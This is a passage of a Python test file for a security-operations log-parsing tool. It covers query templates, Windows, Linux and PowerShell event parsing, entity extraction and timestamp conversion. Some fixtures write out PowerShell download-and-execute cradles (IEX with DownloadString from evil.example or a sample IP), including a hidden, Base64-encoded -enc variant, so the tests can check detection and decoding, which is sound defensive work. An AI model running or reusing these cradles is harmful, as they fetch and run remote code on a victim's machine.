        and added["label"] == "Pivot by Parent Process"
        and added["body"] == "where(parent_process=#parent_process)",
    )

    qt_db.update_query_template(new_id, "leql", "rapid7_endpoint_process", "Pivot by Parent Process (updated)", "where(parent_process=#parent_process AND result=#result)")
    updated = qt_db.get_query_template(new_id)
    check(
        "update_query_template changes label/body in place (same id)",
        updated["id"] == new_id
        and updated["label"] == "Pivot by Parent Process (updated)"
        and updated["body"] == "where(parent_process=#parent_process AND result=#result)",
    )

    qt_db.delete_query_template(new_id)
    check("delete_query_template removes the row", qt_db.get_query_template(new_id) is None)

    exported = qt_db.export_query_templates()
    check(
        "export_query_templates returns syntax/profile_id/label/body dicts with no id/timestamps",
        len(exported) == len(SEED_QUERY_TEMPLATES)
        and all(set(e.keys()) == {"syntax", "profile_id", "label", "body"} for e in exported),
    )
    some_ids = [r["id"] for r in qt_db.list_query_templates()[:2]]
    exported_subset = qt_db.export_query_templates(some_ids)
    check("export_query_templates(ids=...) exports just the requested rows", len(exported_subset) == 2)

    imported, skipped = qt_db.import_query_templates(exported)
    check(
        "import_query_templates skips every row that already matches by (syntax, label)",
        imported == 0 and len(skipped) == len(SEED_QUERY_TEMPLATES),
    )

    brand_new = [{"syntax": "kql", "profile_id": "", "label": "Pivot by Custom Field", "body": 'search "#user"'}]
    imported2, skipped2 = qt_db.import_query_templates(brand_new)
    check(
        "import_query_templates imports a genuinely new (syntax, label) combination",
        imported2 == 1 and skipped2 == [],
    )
    check(
        "the newly imported query template is now present in the DB",
        any(r["label"] == "Pivot by Custom Field" and r["syntax"] == "kql" for r in qt_db.list_query_templates()),
    )

    overwrite_target = next(r for r in qt_db.list_query_templates() if r["label"] == "Pivot by Custom Field")
    imported3, skipped3 = qt_db.import_query_templates(
        [{"syntax": "kql", "profile_id": "", "label": "Pivot by Custom Field", "body": 'search "#user" and #host'}],
        overwrite=True,
    )
    reloaded = qt_db.get_query_template(overwrite_target["id"])
    check(
        "import_query_templates(overwrite=True) replaces the existing row's body in place",
        imported3 == 1 and skipped3 == [] and reloaded["body"] == 'search "#user" and #host',
    )

    # "Update Starter Queries": unedited old starters are swapped for the
    # current set; edited ones and the analyst's own queries are kept.
    with tempfile.TemporaryDirectory() as d2:
        up = DB(os.path.join(d2, "upgrade.db"))
        for r in up.list_query_templates():
            up.delete_query_template(r["id"])
        for sx, pid, label, body in LEGACY_SEED_QUERY_TEMPLATES:
            up.add_query_template(sx, pid, label, body)
        edited = next(r for r in up.list_query_templates() if r["label"] == "Pivot by User (SigninLogs)")
        up.update_query_template(edited["id"], "kql", "", edited["label"], edited["body"] + "\n| take 10")
        mine = up.add_query_template("kql", "", "My own query", 'Foo | where Bar == "{ip}"')
        added, removed = up.update_starter_query_templates()
        labels = {(r["syntax"], r["label"]) for r in up.list_query_templates()}
        check("update_starter_query_templates removes unedited old starters",
              removed == len(LEGACY_SEED_QUERY_TEMPLATES) - 1
              and ("kql", "Pivot by Source IP (SigninLogs)") not in labels)
        check("update_starter_query_templates keeps an edited old starter and the analyst's own query",
              up.get_query_template(edited["id"]) is not None and up.get_query_template(mine) is not None)
        check("update_starter_query_templates adds every current starter",
              added == len(SEED_QUERY_TEMPLATES)
              and all((sx, label) in labels for sx, _p, label, _b in SEED_QUERY_TEMPLATES))
        check("running update_starter_query_templates again changes nothing",
              up.update_starter_query_templates() == (0, 0))
        up.conn.close()

    # ...and it happens by itself, once, when an older database is opened.
    with tempfile.TemporaryDirectory() as d3:
        path = os.path.join(d3, "old.db")
        old = DB(path)
        for r in old.list_query_templates():
            old.delete_query_template(r["id"])
        for sx, pid, label, body in LEGACY_SEED_QUERY_TEMPLATES:
            old.add_query_template(sx, pid, label, body)
        old.conn.execute("PRAGMA user_version = 0")     # as an older AlertForge left it
        old.conn.commit()
        old.conn.close()
        reopened = DB(path)
        labels = {r["label"] for r in reopened.list_query_templates()}
        check("opening an older database swaps in the new starter queries automatically",
              "Sign-ins (SigninLogs)" in labels and "Pivot by Source IP (SigninLogs)" not in labels)
        gone = next(r for r in reopened.list_query_templates() if r["label"] == "Sign-ins (SigninLogs)")
        reopened.delete_query_template(gone["id"])
        reopened.conn.close()
        again = DB(path)
        check("the upgrade runs only once - a starter deleted afterwards stays deleted",
              not any(r["label"] == "Sign-ins (SigninLogs)" for r in again.list_query_templates()))
        again.conn.close()
    fresh_dir = tempfile.mkdtemp()
    fresh = DB(os.path.join(fresh_dir, "fresh.db"))
    check("a new database starts with exactly the current starter set",
          len(fresh.list_query_templates()) == len(SEED_QUERY_TEMPLATES)
          and fresh.conn.execute("PRAGMA user_version").fetchone()[0] == DB.DATA_VERSION)
    fresh.conn.close()

check("filled_fields_first puts fields with values first, keeping each group's order",
      filled_fields_first(["user", "host", "src_ip", "process", "cmdline"],
                          {"user": "", "host": "WS-1", "src_ip": "  ", "process": "cmd.exe"})
      == ["host", "process", "user", "src_ip", "cmdline"])
check("filled_fields_first with nothing parsed keeps the original order",
      filled_fields_first(["a", "b"], {}) == ["a", "b"])

# guess_text_tool: which decode to run when a value is sent to Text Tools
import base64 as _b64
_ps = _b64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a')".encode("utf-16-le")).decode()
check("guess_text_tool: a PowerShell -EncodedCommand payload is Base64", guess_text_tool(_ps) == "base64_decode")
check("guess_text_tool: Base64 split over lines still counts", guess_text_tool(_ps[:40] + "\n" + _ps[40:]) == "base64_decode")
check("guess_text_tool: a file hash is not Base64",
      guess_text_tool("a" * 64) is None and guess_text_tool("d41d8cd98f00b204e9800998ecf8427e") is None)
check("guess_text_tool: ordinary words and identifiers are left alone",
      guess_text_tool("svchost.exe") is None and guess_text_tool("ThisIsJustSomeLongIdentifierName") is None)
check("guess_text_tool: binary data isn't treated as readable Base64",
      guess_text_tool(_b64.b64encode(bytes(range(256))).decode()) is None)
check("guess_text_tool: %XX escapes mean URL decode",
      guess_text_tool("cmd%20%2Fc%20whoami") == "url_decode" and guess_text_tool("100%") is None)

# split_log_entries: several logs pasted into one box -> one text each
_two_pretty = '{\n  "a": 1\n}\n\n{\n  "b": 2\n}'
check("split_log_entries: two pretty-printed objects back to back", split_log_entries(_two_pretty) == ['{\n  "a": 1\n}', '{\n  "b": 2\n}'])
check("split_log_entries: one object per line, or comma-separated",
      len(split_log_entries('{"a":1}\n{"b":2}')) == 2 and len(split_log_entries('{"a":1},\n{"b":2}')) == 2)
check("split_log_entries: a JSON array of objects", len(split_log_entries('[{"a":1},{"b":2},{"c":3}]')) == 3)
check("split_log_entries: an unescaped Windows path still splits",
      len(split_log_entries('{"a":"C:\\Windows"}\n{"b":2}')) == 2)
check("split_log_entries: a single log, a fragment, or trailing junk is not split",
      split_log_entries('{"a":1}') == [] and split_log_entries('"a": 1, "b": 2') == []
      and split_log_entries('{"a":1}\ngarbage') == [] and split_log_entries("") == [])

# get_path: [Key!=value], [Key=@other.path] and [*]
_chat = {"source_json": {"OrganizationId": "org-a", "Members": [
    {"OrganizationId": "org-b", "DisplayName": "Ext Person", "UPN": "ext@fabrikam.example"},
    {"OrganizationId": "org-a", "DisplayName": "Jane Doe", "UPN": "jdoe@contoso.com"}],
    "ParticipantInfo": {"ParticipatingSIPDomains": [{"DomainName": "contoso.com", "TenantId": "org-a"},
                                                    {"DomainName": "fabrikam.example", "TenantId": "org-b"}]}}}
check("get_path: [Key!=value] finds the first entry that doesn't match",
      get_path(_chat, "source_json.Members[OrganizationId!=org-a].UPN") == "ext@fabrikam.example")
check("get_path: [Key=@path] compares with another value from the log",
      get_path(_chat, "source_json.Members[OrganizationId=@source_json.OrganizationId].DisplayName") == "Jane Doe"
      and get_path(_chat, "source_json.ParticipantInfo.ParticipatingSIPDomains[TenantId!=@source_json.OrganizationId].DomainName")
      == "fabrikam.example")
check("get_path: an @path that doesn't exist finds nothing",
      get_path(_chat, "source_json.Members[OrganizationId=@source_json.Nope].UPN") is None)
check("get_path: [*] collects from every list item",
      get_path(_chat, "source_json.Members[*].DisplayName") == ["Ext Person", "Jane Doe"])
_teams = mapper.parse(json.dumps({"timestamp": "2026-11-24T17:11:58Z", "source_user": "Jane Doe", "service": "o365",
                                  "action": "ChatCreated", "source_account": "jdoe@contoso.com",
                                  "source_json": dict(_chat["source_json"], Operation="ChatCreated",
                                                      CommunicationType="OneOnOne", Workload="MicrosoftTeams")}))["canonical"]
check("Entra profile: a Teams chat from another tenant names the external sender, domain and internal user",
      _teams.get("chat_external_user") == "Ext Person" and _teams.get("chat_external_upn") == "ext@fabrikam.example"
      and _teams.get("chat_external_domain") == "fabrikam.example" and _teams.get("chat_internal_user") == "Jane Doe"
      and _teams.get("chat_type") == "OneOnOne" and _teams.get("operation") == "ChatCreated")

# Text Tools: UTC timestamps -> Pacific / Mountain / Eastern
_out = text_tool_convert_utc("11/30/2026, 9:08:47.699 AM\n\n2026-11-30T09:08:47.6996324Z\n\n2026-11-30T18:46:28.000Z")
check("convert_utc reads Sentinel's US format and ISO with 7- or 3-digit fractions",
      _out.count("Pacific:  11/30/2026 1:08:47 AM PST") == 2 and "Pacific:  11/30/2026 10:46:28 AM PST" in _out
      and "Mountain: 11/30/2026 11:46:28 AM MST" in _out and "Eastern:  11/30/2026 1:46:28 PM EST" in _out)
check("convert_utc applies daylight saving and moves the date back when needed",
      "Pacific:  7/3/2026 7:30:00 PM PDT" in text_tool_convert_utc("2026-07-04T02:30:00Z"))
_spring = text_tool_convert_utc("2026-03-08T09:59:59Z 2026-03-08T10:00:00Z")
check("convert_utc switches to daylight time exactly at 2:00 AM local",
      "Pacific:  3/8/2026 1:59:59 AM PST" in _spring and "Pacific:  3/8/2026 3:00:00 AM PDT" in _spring)
check("convert_utc: 'Nov 30, 2026 6:46:28 PM', epoch milliseconds and an explicit offset",
      "10:46:28 AM PST" in text_tool_convert_utc("Nov 30, 2026 6:46:28 PM")
      and "Eastern:  11/20/2026 10:08:47 PM EST" in text_tool_convert_utc("1795230527000")
      and "Pacific:  11/30/2026 10:46:28 AM PST" in text_tool_convert_utc("2026-11-30T13:46:28-05:00"))
check("convert_utc finds several timestamps inside other text, in order",
      [o for o, _d in find_utc_timestamps("start 2026-11-30T18:46:28Z then 11/30/2026, 9:08:47 AM end")]
      == ["2026-11-30T18:46:28Z", "11/30/2026, 9:08:47 AM"])
check("convert_utc says so when there's no timestamp", text_tool_convert_utc("hello").startswith("[no timestamps found"))
check("guess_text_tool: pasted timestamps are converted, a log line containing one is not",
      guess_text_tool("2026-11-30T09:08:47.6996324Z") == "convert_utc"
      and guess_text_tool("11/30/2026, 9:08:47.699 AM\n2026-11-30T18:46:28.000Z") == "convert_utc"
      and guess_text_tool("user jdoe signed in at 2026-11-30T09:08:47Z") is None)

# check_output_before_copy: what Copy Output warns about
_known = set(CANONICAL_FIELDS) | {"analysis", "chat_external_domain"}
_ok = ("Our SOC detected suspicious chat requests for user Jane Doe ( jdoe@contoso.com ).\n\n"
       "We have not seen chat requests from this domain ( fabrikam.example ) before.\n\nThank You\nSOC Team")
check("copy check: a clean write-up passes", check_output_before_copy(_ok, _known) == [])
check("copy check: ticket numbers and hashtags aren't flagged",
      check_output_before_copy("Escalated per INC0012345, see #1234 and case #42.", _known) == [])
_c = check_output_before_copy(_ok.replace("fabrikam.example", "#chat_external_domain"), _known)
check("copy check: an unfilled template value is reported", len(_c) == 1 and "#chat_external_domain" in _c[0][0])
_c = check_output_before_copy(_ok + "\n\n" + _ok, _known)
check("copy check: a write-up pasted twice is one 'paragraphs appear more than once' warning",
      len(_c) == 1 and "appear more than once" in _c[0][0] and len(_c[0][1]) == 3)
_c = [m for m, _s in check_output_before_copy(
    "Escalated per XXXXX. No further action required, determined to be a false positive.\n"
    "User REDACTED. No further action required, determined to be a false positive. Kill <malicious process>.", _known)]
check("copy check: XXXX, REDACTED, <placeholder> and a repeated sentence",
      any("XXXX" in m for m in _c) and any("REDACTED" in m for m in _c)
      and any("<malicious process>" in m for m in _c) and any("Repeated sentence" in m for m in _c))
check("copy check: a link in angle brackets isn't a placeholder",
      check_output_before_copy("See <https://evil.example/a> for details.", _known) == [])

# Alert text with an entity table (Sentinel incident page copied as text)
_alert = ("Failed Azure Portal logins\n\nDescription\n\nIdentifies failed login attempts to the Azure Portal.\n\n"
          "Entities\n\nEntity\tEntity type\n2001:db8:28::8bdc\tIp\n2001:db8:19::e065\tIp\nJane Doe\tAccount\n"
          "203.0.113.7\tIp\nws-0142\tHost\nhttps://evil.example/a\tUrl\ninvoice.exe\tFile\n"
          + "a" * 64 + "\tFileHash\n2001:db8:28::8bdc\tIp\n")
_rows = parse_entity_table(_alert)
check("parse_entity_table reads value + type rows, skips the header, drops duplicates",
      [v for f, v in _rows if f == "entity_ips"] == ["2001:db8:28::8bdc", "2001:db8:19::e065", "203.0.113.7"]
      and ("entity_accounts", "Jane Doe") in _rows and ("entity_hashes", "a" * 64) in _rows
      and not any(v == "Entity" for _f, v in _rows))
check("parse_entity_table also reads columns separated by spaces",
      parse_entity_table("Kim Lee     Account\n198.51.100.9   Ip") == [("entity_accounts", "Kim Lee"), ("entity_ips", "198.51.100.9")])
_res = mapper.parse(_alert)
check("Parse Logs reads pasted alert text with an entity table",
      _res["label"] == "Alert text (entities)" and _res["canonical"]["user"] == "Jane Doe"
      and _res["canonical"]["src_ip"] == "2001:db8:28::8bdc; 2001:db8:19::e065; 203.0.113.7"
      and _res["canonical"]["host"] == "ws-0142" and _res["canonical"]["entity_urls"] == "https://evil.example/a"
      and _res["canonical"]["entity_files"] == "invoice.exe" and _res["canonical"]["alert_name"] == "Failed Azure Portal logins"
      and _res["canonical"]["description"].startswith("Identifies failed login attempts"))
check("the parse summary counts each kind",
      "3 IP addresses, 1 account, 1 host, 1 URL, 1 file, 1 file hash" in _res["warnings"][0])
check("text without an entity table isn't treated as alert text", parse_alert_text("just some words here") is None)
_ex = text_tool_extract_entities(_alert)
check("Extract Entities groups values by type",
      _ex.startswith("IP addresses (3)\n2001:db8:28::8bdc") and "Accounts (1)\nJane Doe" in _ex)
check("Extract Entities finds IPs, emails, URLs and hashes in plain text",
      text_tool_extract_entities("from 203.0.113.5 by bob@contoso.com via https://x.example/p")
      == "Email addresses (1)\nbob@contoso.com\n\nURLs (1)\nhttps://x.example/p\n\nIP addresses (1)\n203.0.113.5")
check("guess_text_tool: an entity table is listed by type", guess_text_tool(_alert) == "extract_entities")

# Windows Security events forwarded by NXLog / Bindplane: the event is JSON text inside "message"
_bp_pasted = '"message": "{\\"EventTime\\":\\"2026-12-08T08:15:24.335493-08:00\\",\\"Hostname\\":\\"dc07.corp.contoso.com\\",\\"Keywords\\":-9214364837600034816,\\"EventType\\":\\"AUDIT_SUCCESS\\",\\"SeverityValue\\":2,\\"Severity\\":\\"INFO\\",\\"EventID\\":4728,\\"SourceName\\":\\"Microsoft-Windows-Security-Auditing\\",\\"ProviderGuid\\":\\"{54849625-5478-4994-A5BA-3E3B0328C30D}\\",\\"Version\\":0,\\"Task\\":13826,\\"OpcodeValue\\":0,\\"RecordNumber\\":2145556331,\\"ProcessID\\":904,\\"ThreadID\\":7500,\\"Channel\\":\\"Security\\",\\"Message\\":\\"A member was added to a security-enabled global group.\\\\r\\\\n\\",\\"Category\\":\\"Security Group Management\\",\\"Opcode\\":\\"Info\\",\\"MemberName\\":\\"CN=Jane Doe,OU=Users,OU=Corp,DC=corp,DC=contoso,DC=com\\",\\"MemberSid\\":\\"S-1-5-21-1111111111-2222222222-3333333333-228292\\",\\"TargetUserName\\":\\"intune_Nodejs\\",\\"TargetDomainName\\":\\"CORP\\",\\"TargetSid\\":\\"S-1-5-21-1111111111-2222222222-3333333333-219028\\",\\"SubjectUserSid\\":\\"S-1-5-21-1111111111-2222222222-3333333333-179761\\",\\"SubjectUserName\\":\\"svc_admin\\",\\"SubjectDomainName\\":\\"CORP\\",\\"SubjectLogonId\\":\\"0x9ede9340\\",\\"PrivilegeList\\":\\"-\\",\\"EventReceivedTime\\":\\"2026-12-08 08:15:25\\",\\"SourceModuleName\\":\\"active_directory2\\",\\"SourceModuleType\\":\\"im_msvistalog\\"}"'
_bp_inner_escaped = _bp_pasted.split(": ", 1)[1].strip()[1:-1]
for _label, _text in (("as pasted (no outer braces)", _bp_pasted), ("with braces", "{" + _bp_pasted + "}"),
                      ("Chronicle wrapper", '{"chronicle_log_type":"WINDOWS_AD",' + _bp_pasted + "}"),
                      ("escaped inner text only", _bp_inner_escaped),
                      ("clean inner JSON", json.dumps(json.loads(json.loads('"' + _bp_inner_escaped + '"'))))):
    _r = mapper.parse(_text)
    _c = _r["canonical"]
    check(f"Bindplane/NXLog 4728 ({_label}) is read as a Windows Security Event",
          _r["label"] == "Windows Security Event (NXLog / Bindplane)" and str(_c["event_id"]) == "4728"
          and _c["user"] == "svc_admin" and _c["group"] == "intune_Nodejs" and _c["target_account"] == "Jane Doe"
          and _c["member_dn"].startswith("CN=Jane Doe,OU=Users") and _c["host"] == "dc07.corp.contoso.com"
          and _c["event_type"] == "A member was added to a security-enabled global group."
          and _c["result"] == "AUDIT_SUCCESS")
check("the forwarder's own fields (chronicle_log_type) are kept beside the event's",
      mapper.parse('{"chronicle_log_type":"WINDOWS_AD",' + _bp_pasted + "}")["canonical"]["log_type"] == "WINDOWS_AD")
_cut = mapper.parse(_bp_pasted[:900])
check("a cut-off Bindplane paste still reads what's there, and doesn't guess the user from the group",
      _cut["label"] == "Windows Security Event (NXLog / Bindplane)" and _cut["canonical"]["group"] == "intune_Nodejs"
      and _cut["canonical"]["user"] == "" and _cut["canonical"]["event_type"].startswith("A member was added"))
_tpl = "Account #source_user added the following account to the #group group. User Details: #target_account"
check("the Rapid7-style group template fills from the Bindplane log",
      fill_template(_tpl, mapper.parse(_bp_pasted)["canonical"])
      == "Account svc_admin added the following account to the intune_Nodejs group. User Details: Jane Doe")


def _nx(ev):
    base = {"SourceName": "Microsoft-Windows-Security-Auditing", "Channel": "Security", "Hostname": "dc07",
            "EventReceivedTime": "2026-12-08 08:15:25", "SourceModuleType": "im_msvistalog", "EventTime": "2026-12-08T08:15:24-08:00"}
    return mapper.parse(json.dumps({"message": json.dumps(dict(base, **ev))}))["canonical"]


_l = _nx({"EventID": 4624, "Message": "An account was successfully logged on.", "SubjectUserName": "DC07$",
          "TargetUserName": "jdoe", "LogonType": "3", "IpAddress": "203.0.113.9", "WorkstationName": "WS-0142"})
check("NXLog 4624: user is the account logging on (not the computer account), with source IP and logon type",
      _l["user"] == "jdoe" and _l["src_ip"] == "203.0.113.9" and _l["logon_type"] == "3"
      and _l["workstation"] == "WS-0142" and _l["group"] in (None, ""))
_f = _nx({"EventID": 4625, "Message": "An account failed to log on.", "SubjectUserName": "-", "TargetUserName": "admin",
          "IpAddress": "-", "SubStatus": "0xC000006A"})
check("NXLog 4625: '-' values are blank", _f["user"] == "admin" and _f["src_ip"] == "" and _f["sub_status"] == "0xC000006A")
_n = _nx({"EventID": 4720, "Message": "A user account was created.", "SubjectUserName": "adm_jsmith", "TargetUserName": "newuser1"})
check("NXLog 4720: user is the admin, target_account the new account",
      _n["user"] == "adm_jsmith" and _n["target_account"] == "newuser1")

check("unwrap_embedded_json replaces the wrapper field with the event inside it",
      unwrap_embedded_json({"message": '{"Message": "inner", "EventID": 1}', "log_id": "x"})
      == ({"log_id": "x", "Message": "inner", "EventID": 1}, "message"))
check("unwrap_embedded_json leaves ordinary text messages alone",
      unwrap_embedded_json({"message": "User logged on", "id": 1}) == ({"message": "User logged on", "id": 1}, None))
check("field spec 'path?guard' and 'path?!guard'",
      get_field_value({"a": "1", "g": "x"}, "a?g") == "1" and get_field_value({"a": "1"}, "a?g") is None
      and get_field_value({"a": "1"}, "a?!g") == "1" and get_field_value({"a": "1", "g": "x"}, "a?!g||literal:no") == "no")


# Linux: auditd records and sshd syslog lines, raw or inside a forwarder's "message"
_aud_raw = ('<158>1 2026-12-08T08:24:27.221778-08:00 lnxweb01 audispd 925 - - type=USER_AUTH '
            'msg=audit(1796747067.220:560718): pid=1989306 uid=0 auid=4294967295 ses=4294967295 '
            "msg='op=PAM:authentication grantors=? acct=\"jdoe\" exe=\"/usr/sbin/sshd\" hostname=10.0.250.136 "
            "addr=10.0.250.136 terminal=ssh res=failed' UID=\"root\" AUID=\"unset\"")
for _label, _text in (("raw line", _aud_raw),
                      ("Chronicle wrapper", json.dumps({"chronicle_log_type": "LINUX_OS", "message": _aud_raw}))):
    _r = mapper.parse(_text)
    _c = _r["canonical"]
    check(f"auditd USER_AUTH ({_label}) is read as a Linux Audit Event",
          _r["label"] == "Linux Audit Event (auditd)" and _c["user"] == "jdoe" and _c["host"] == "lnxweb01"
          and _c["src_ip"] == "10.0.250.136" and _c["process"] == "/usr/sbin/sshd" and _c["result"] == "failed"
          and _c["event_type"] == "USER_AUTH" and _c["action"] == "PAM:authentication"
          and _c["uid_name"] == "root" and _c["auid"] == "" and _c["event_id"] == "560718"
          and _c["audit_time"] == "2026-12-08T16:24:27.220Z" and not _r["warnings"])
check("Chronicle's log type is kept for Linux logs too",
      mapper.parse(json.dumps({"chronicle_log_type": "LINUX_OS", "message": _aud_raw}))["canonical"]["log_type"] == "LINUX_OS")
_bare = mapper.parse("type=USER_LOGIN msg=audit(1796747067.220:560719): pid=1 uid=0 auid=1000 ses=12 "
                     "msg='op=login acct=726F6F74 exe=\"/usr/sbin/sshd\" hostname=? addr=203.0.113.9 terminal=sshd res=success'")
check("a bare audit record (no syslog header) parses, and hex-encoded acct is decoded",
      _bare["label"] == "Linux Audit Event (auditd)" and _bare["canonical"]["user"] == "root"
      and _bare["canonical"]["src_ip"] == "203.0.113.9" and _bare["canonical"]["result"] == "success")
_ssh = "Dec  8 08:24:27 lnxweb01 sshd[1989306]: Failed password for invalid user admin from 203.0.113.7 port 52144 ssh2"
for _label, _text in (("raw line", _ssh), ("wrapped", json.dumps({"message": _ssh}))):
    _r = mapper.parse(_text)
    _c = _r["canonical"]
    check(f"sshd failed password ({_label}) is read as Linux Syslog with user and source IP",
          _r["label"] == "Linux Syslog" and _c["user"] == "admin" and _c["src_ip"] == "203.0.113.7"
          and _c["src_port"] == "52144" and _c["result"] == "Failed" and _c["host"] == "lnxweb01")
check("parse_kv_text unquotes values and opens up a nested msg='...'",
      parse_kv_text("a=1 b=\"two words\" msg='c=3 d=\"x\"'") == {"a": "1", "b": "two words", "c": "3", "d": "x", "audit_msg": "c=3 d=\"x\""})
check("plain prose isn't mistaken for a syslog/key=value log", parse_syslog_text("just some words here") is None)


# PowerShell: script block logging (4104) and module logging (4103), as NXLog/Chronicle forward them
_ps_script = ("function Get-Thing([string] $u)\r\n{\r\n\t$wc = New-Object System.Net.WebClient\r\n"
              "\t$wc.DownloadString(\"http://198.51.100.7/a.ps1\")\r\n}")
_ps4104 = {"EventTime": "2026-12-04T12:02:09.407944-08:00", "Hostname": "app01.corp.contoso.com", "EventType": "VERBOSE",
           "Severity": "DEBUG", "EventID": 4104, "SourceName": "Microsoft-Windows-PowerShell",
           "Channel": "Microsoft-Windows-PowerShell/Operational", "Domain": "NT AUTHORITY", "AccountName": "SYSTEM",
           "UserID": "S-1-5-18", "Message": "", "Category": "Execute a Remote Command", "MessageNumber": "1",
           "MessageTotal": "1", "ScriptBlockText": _ps_script, "ScriptBlockId": "af1edbef-3dc1-471a-8fcc-eed0857f863c",
           "EventReceivedTime": "2026-12-04 12:02:09", "SourceModuleName": "powershell", "SourceModuleType": "im_msvistalog"}
_r = mapper.parse(json.dumps({"chronicle_log_type": "POWERSHELL", "message": json.dumps(_ps4104)}))
_c = _r["canonical"]
check("PowerShell 4104 is its own profile (not the generic Windows Security one) and keeps the whole script",
      _r["label"] == "PowerShell Script Block (4104)" and _c["cmdline"] == _ps_script and _c["user"] == "SYSTEM"
      and _c["host"] == "app01.corp.contoso.com" and _c["event_id"] == "4104" and _c["script_part"] == "1"
      and _c["urls_and_ips"] == "http://198.51.100.7/a.ps1" and _c["log_type"] == "POWERSHELL" and not _r["warnings"])
_enc = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://evil.example/x')".encode("utf-16-le")).decode()
_ps4103 = {"EventTime": "2026-12-04T12:02:09-08:00", "Hostname": "ws01", "EventID": 4103,
           "SourceName": "Microsoft-Windows-PowerShell", "Channel": "Microsoft-Windows-PowerShell/Operational",
           "AccountName": "jdoe", "Domain": "CORP", "Severity": "INFO",
           "ContextInfo": "        Severity = Informational\r\n        Host Name = ConsoleHost\r\n"
                          "        Host Application = powershell.exe -NoP -W Hidden -enc " + _enc + "\r\n"
                          "        Command Name = Invoke-WebRequest\r\n        Command Type = Cmdlet\r\n"
                          "        Script Name = \r\n        User = CORP\\jdoe\r\n",
           "Payload": "CommandInvocation(Invoke-WebRequest): \"Invoke-WebRequest\"\r\n"
                      "ParameterBinding(Invoke-WebRequest): name=\"Uri\"; value=\"http://evil.example/x\"\r\n",
           "EventReceivedTime": "2026-12-04 12:02:10", "SourceModuleType": "im_msvistalog"}
_r = mapper.parse(json.dumps({"message": json.dumps(_ps4103)}))
_c = _r["canonical"]
check("PowerShell 4103: ContextInfo is split into fields and -enc is decoded",
      _r["label"] == "PowerShell Command (4103)" and _c["user"] == "CORP\\jdoe" and _c["process"] == "powershell.exe"
      and _c["command_name"] == "Invoke-WebRequest" and _c["event_type"] == "Invoke-WebRequest"
      and _c["decoded_command"] == "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/x')"
      and _c["urls_and_ips"] == "http://evil.example/x" and _c["script_name"] == "")
check("ps_encoded_command finds -EncodedCommand anywhere and ignores command lines without one",
      TRANSFORMS["ps_encoded_command"]("C:\\x\\powershell.exe -ExecutionPolicy Bypass -EncodedCommand " + _enc).startswith("IEX")
      and TRANSFORMS["ps_encoded_command"]("powershell.exe -File c:\\x.ps1") == "")
check("program_from_cmdline handles quoted paths, paths with spaces and bare names",
      TRANSFORMS["program_from_cmdline"]('"C:\\Program Files\\a b\\x.exe" /s') == "C:\\Program Files\\a b\\x.exe"
      and TRANSFORMS["program_from_cmdline"]("C:\\Program Files\\a b\\x.exe /s") == "C:\\Program Files\\a b\\x.exe"
      and TRANSFORMS["program_from_cmdline"]("cmd /c whoami") == "cmd")
check("field_preview keeps short values and squeezes long multi-line ones onto one line",
      field_preview("10.0.0.1") == "10.0.0.1"
      and field_preview(_ps_script).startswith("function Get-Thing([string] $u) { $wc = New-Object")
      and field_preview(_ps_script).endswith("(5 lines)") and "\n" not in field_preview(_ps_script)
      and field_preview("x" * 300).endswith("...") and len(field_preview("x" * 300)) == 163)

print("\nALL TESTS PASSED")
